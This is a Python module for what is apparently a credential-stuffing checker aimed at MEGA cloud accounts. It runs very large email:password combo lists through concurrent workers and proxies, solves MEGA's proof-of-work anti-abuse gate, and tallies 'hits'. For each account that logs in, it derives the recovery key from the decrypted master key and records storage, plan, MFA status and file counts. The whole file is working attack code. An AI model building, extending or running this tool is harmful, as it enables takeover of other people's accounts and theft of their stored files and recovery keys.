"""MEGA account validator.

Public entry point used by :class:`core.credential_tester.CredentialTester` and
the Telegram bot. Kept import-compatible with the previous implementation
(``AccountResult``, ``MegaAuthenticator.check_accounts`` / ``stop`` /
``get_stats``) but rewritten on top of the async transport in
:mod:`core.mega`.

What changed and why:

* The old path depended on ``mega.py``, which is abandoned and crashes on
  Python >= 3.11 (``asyncio.coroutine`` removal). It also spoke a login flow
  MEGA retired, and had no handling for the ``HTTP 402`` + ``X-Hashcash``
  proof-of-work gate. That library is no longer imported anywhere here.
* Classification is now explicit: only a real credential rejection from MEGA
  counts as ``fail``. Transport problems and PoW rejections are ``error`` and
  are retried, so a flaky network can never be reported as a dead account.
* Enrichment (storage, plan, file counts) runs only for confirmed hits, off the
  hot path, so per-combo latency stays dominated by a single ``us0``/``us``.
"""

from __future__ import annotations

import asyncio
import collections
import logging
import time
from dataclasses import dataclass, field
from datetime import datetime, timezone
from typing import Any, Callable, Dict, List, Optional, Sequence

from .mega.client import BAD_CREDENTIALS, MegaAuthError, MegaClient
from .mega.crypto import a32_to_bytes, b64d, b64e, decrypt_a32, str_to_a32
from .mega.pow import SolverPool

logger = logging.getLogger(__name__)

GB = 1024 ** 3

# MEGA user types as returned by the ``ug`` command.
ACCOUNT_TYPES = {
    0: "FREE",
    1: "PRO_I",
    2: "PRO_II",
    3: "PRO_III",
    4: "PRO_LITE",
}


@dataclass
class AccountResult:
    """Outcome of validating a single ``email:password`` pair."""

    email: str
    password: str
    status: str  # 'hit' | 'fail' | 'error'
    account_type: str = "UNKNOWN"
    is_pro: bool = False
    total_gb: float = 0.0
    used_gb: float = 0.0
    free_gb: float = 0.0
    file_count: int = 0
    folder_count: int = 0
    user_info: Dict = field(default_factory=dict)
    recovery_key: str = "N/A"
    pro_expires: Optional[str] = None
    mfa_enabled: bool = False
    error: str = ""
    position: int = 0
    timestamp: str = ""
    response_time: float = 0.0

    def as_dict(self) -> Dict[str, Any]:
        return {
            "email": self.email,
            "password": self.password,
            "status": self.status,
            "account_type": self.account_type,
            "is_pro": self.is_pro,
            "total_gb": self.total_gb,
            "used_gb": self.used_gb,
            "free_gb": self.free_gb,
            "file_count": self.file_count,
            "folder_count": self.folder_count,
            "recovery_key": self.recovery_key,
            "pro_expires": self.pro_expires,
            "mfa_enabled": self.mfa_enabled,
            "error": self.error,
            "position": self.position,
            "timestamp": self.timestamp,
            "response_time": round(self.response_time, 3),
        }


class MegaAuthenticator:
    """High-throughput MEGA validator.

    ``check_accounts`` is a coroutine. The previous sync signature is still
    available via :meth:`check_accounts_sync` for scripts that cannot await.
    """

    def __init__(
        self,
        max_threads: int = 100,
        *,
        concurrency: Optional[int] = None,
        proxies: Optional[Sequence[str]] = None,
        enrich: bool = True,
        timeout: float = 25.0,
    ) -> None:
        # Concurrency is network-bound, not OS-thread-bound; default to a
        # sensible multiple of the old "threads" knob.
        self.concurrency = concurrency or max(4, min(64, (max_threads or 16) // 2))
        self.proxies = list(proxies or [])
        self.enrich = enrich
        self.timeout = timeout
        self.solver = SolverPool()
        self.lock = asyncio.Lock()
        self.stats: Dict[str, Any] = {
            "total": 0,
            "checked": 0,
            "hits": 0,
            "fails": 0,
            "errors": 0,
            "start_time": 0.0,
            "current_cpm": 0,
            "stop_requested": False,
            "stop_reason": "",
            "pow_solves": 0,
            "requests": 0,
            "latencies": [],
        }
        logger.info(
            "MegaAuthenticator ready: concurrency=%d pow_parallel=%d enrich=%s",
            self.concurrency,
            self.solver.capacity,
            enrich,
        )

    # -- public API --------------------------------------------------------
    async def check_accounts(
        self,
        accounts: List[Dict],
        progress_callback: Optional[Callable] = None,
        on_result: Optional[Callable] = None,
        retain_all: bool = True,
        *,
        max_errors: Optional[int] = None,
        stop_after_hits: Optional[int] = None,
    ) -> List[AccountResult]:
        """Validate ``[{'email': ..., 'password': ...}, ...]`` concurrently.

        ``on_result`` is invoked per completed account so callers can stream
        results to disk and survive a crash without losing hours of work.

        Set ``retain_all=False`` when streaming a large file: only hits and
        errors are kept in memory, so a 400k-line list does not hold 400k
        result objects (the state file remains the full record).

        Work is pulled from a shared queue by ``concurrency`` workers rather
        than one task per row, so a 400k-row list allocates a few hundred
        objects instead of 400k tasks. ``max_errors`` and ``stop_after_hits``
        are circuit breakers: a run that starts erroring because the network or
        the IP budget collapsed stops instead of burning the whole list.
        """
        total = len(accounts)
        self.stats.update(
            total=total,
            checked=0,
            hits=0,
            fails=0,
            errors=0,
            start_time=time.time(),
            current_cpm=0,
            stop_requested=False,
            stop_reason="",
            latencies=[],
        )
        results: List[AccountResult] = []
        pending = collections.deque(enumerate(accounts, 1))

        async with MegaClient(
            concurrency=self.concurrency,
            solver=self.solver,
            proxies=self.proxies,
            timeout=self.timeout,
        ) as client:
            async def worker() -> None:
                while not self.stats["stop_requested"]:
                    try:
                        position, account = pending.popleft()
                    except IndexError:
                        return
                    result = await self._check_one(client, account, position)
                    async with self.lock:
                        self.stats["checked"] += 1
                        key = "hits" if result.status == "hit" else "fails" if result.status == "fail" else "errors"
                        self.stats[key] += 1
                        self.stats["latencies"].append(result.response_time)
                        elapsed = time.time() - self.stats["start_time"]
                        if elapsed > 0:
                            self.stats["current_cpm"] = int(self.stats["checked"] / elapsed * 60)
                        self._check_breakers(max_errors, stop_after_hits)
                        if progress_callback and (
                            self.stats["checked"] % 25 == 0 or self.stats["checked"] == total
                        ):
                            try:
                                progress_callback(self.stats["checked"], total, dict(self.stats))
                            except Exception:  # a bad callback must not kill the run
                                logger.exception("progress_callback raised")
                    if result.status == "hit":
                        logger.info("HIT %s (%s)", result.email, result.account_type)
                    if retain_all or result.status in ("hit", "error"):
                        results.append(result)
                    if on_result:
                        try:
                            on_result(result)
                        except Exception:
                            logger.exception("on_result callback raised")

            workers = [
                asyncio.create_task(worker())
                for _ in range(max(1, min(self.concurrency, total)))
            ]
            await asyncio.gather(*workers)

        self.stats["pow_solves"] += client.pow_solves
        self.stats["requests"] += client.requests_made
        logger.info(
            "MEGA run complete: %d checked, %d hits, %d fails, %d errors, %d PoW solves%s",
            self.stats["checked"],
            self.stats["hits"],
            self.stats["fails"],
            self.stats["errors"],
            client.pow_solves,
            f" (stopped: {self.stats['stop_reason']})" if self.stats["stop_reason"] else "",
        )
        return results

    def _check_breakers(self, max_errors: Optional[int], stop_after_hits: Optional[int]) -> None:
        """Trip the run-wide stop flag once a breaker threshold is reached."""
        if self.stats["stop_requested"]:
            return
        if max_errors and self.stats["errors"] >= max_errors:
            self.stats["stop_requested"] = True
            self.stats["stop_reason"] = f"{self.stats['errors']} errors (limit {max_errors})"
            logger.warning("stopping: %s", self.stats["stop_reason"])
        elif stop_after_hits and self.stats["hits"] >= stop_after_hits:
            self.stats["stop_requested"] = True
            self.stats["stop_reason"] = f"{self.stats['hits']} hits (limit {stop_after_hits})"
            logger.warning("stopping: %s", self.stats["stop_reason"])


    def check_accounts_sync(
        self,
        accounts: List[Dict],
        progress_callback: Optional[Callable] = None,
    ) -> List[AccountResult]:
        """Blocking wrapper for CLI/legacy callers without a running loop."""
        return asyncio.run(self.check_accounts(accounts, progress_callback))

    def stop(self) -> None:
        self.stats["stop_requested"] = True
        logger.info("Stop requested for MEGA authenticator")

    def get_stats(self) -> Dict:
        stats = dict(self.stats)
        latencies = sorted(stats.pop("latencies", []) or [])
        if latencies:
            def pct(p: float) -> float:
                return round(latencies[min(len(latencies) - 1, int(len(latencies) * p))], 3)
            stats["latency_p50"] = pct(0.5)
            stats["latency_p95"] = pct(0.95)
            stats["latency_max"] = latencies[-1]
        else:
            stats["latency_p50"] = stats["latency_p95"] = stats["latency_max"] = 0.0
        return stats

    def close(self) -> None:
        self.solver.close()

    # -- internals ---------------------------------------------------------
    async def _check_one(self, client: MegaClient, account: Dict, position: int) -> AccountResult:
        start = time.time()
        email = (account.get("email") or "").strip()
        password = account.get("password") or ""
        stamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

        def build(status: str, **kwargs: Any) -> AccountResult:
            return AccountResult(
                email=email,
                password=password,
                status=status,
                position=position,
                timestamp=stamp,
                response_time=time.time() - start,
                **kwargs,
            )

        if not email or not password or "@" not in email:
            return build("error", error="invalid credential format")

        try:
            session = await client.login(email, password)
        except MegaAuthError as exc:
            # Only a genuine credential rejection is a failed credential. A
            # malformed login response or a blocked account is an error, so a
            # later --resume run retries it instead of burying it as a dead row.
            status = "fail" if exc.code in BAD_CREDENTIALS else "error"
            return build(status, error=str(exc))
        except Exception as exc:  # transport / PoW exhaustion
            logger.debug("transport failure for %s: %s", email, exc)
            return build("error", error=f"transport: {exc}")

        result = build("hit")
        try:
            result.recovery_key = await asyncio.to_thread(_recovery_key, session)
        except Exception:
            logger.debug("recovery key derivation failed for %s", email, exc_info=True)

        if self.enrich:
            try:
                await self._enrich(client, session["sid"], result)
            except Exception as exc:
                logger.debug("enrichment failed for %s: %s", email, exc)
        return result

    async def _enrich(self, client: MegaClient, sid: str, result: AccountResult) -> None:
        storage, info = await asyncio.gather(
            client.storage(sid),
            client.user_info(sid),
            return_exceptions=True,
        )
        if isinstance(storage, dict):
            result.total_gb = round(storage["total"] / GB, 2)
            result.used_gb = round(storage["used"] / GB, 2)
            result.free_gb = round(max(0.0, result.total_gb - result.used_gb), 2)

        if isinstance(info, dict) and info:
            result.user_info = info
            user_type = info.get("ut")
            if isinstance(user_type, int):
                result.account_type = ACCOUNT_TYPES.get(user_type, f"TYPE_{user_type}")
                result.is_pro = user_type > 0
            result.mfa_enabled = bool(info.get("mfa"))
            expires = info.get("pro")
            if isinstance(expires, (int, float)) and expires > 0:
                result.pro_expires = datetime.fromtimestamp(expires, tz=timezone.utc).strftime("%Y-%m-%d")

        # Fall back to quota when the API omits the type.
        if result.account_type == "UNKNOWN" and result.total_gb:
            result.is_pro = result.total_gb > 25  # free tier is 20 GB
            result.account_type = "PRO" if result.is_pro else "FREE"

        try:
            files, folders = await client.file_counts(sid)
            result.file_count, result.folder_count = files, folders
        except Exception:
            logger.debug("file count failed", exc_info=True)


def _recovery_key(session: Dict) -> str:
    """MEGA recovery key = base64url of the decrypted master key."""
    master = decrypt_a32(str_to_a32(b64d(session["master_key"])), session["aes_key"])
    return b64e(a32_to_bytes(master))
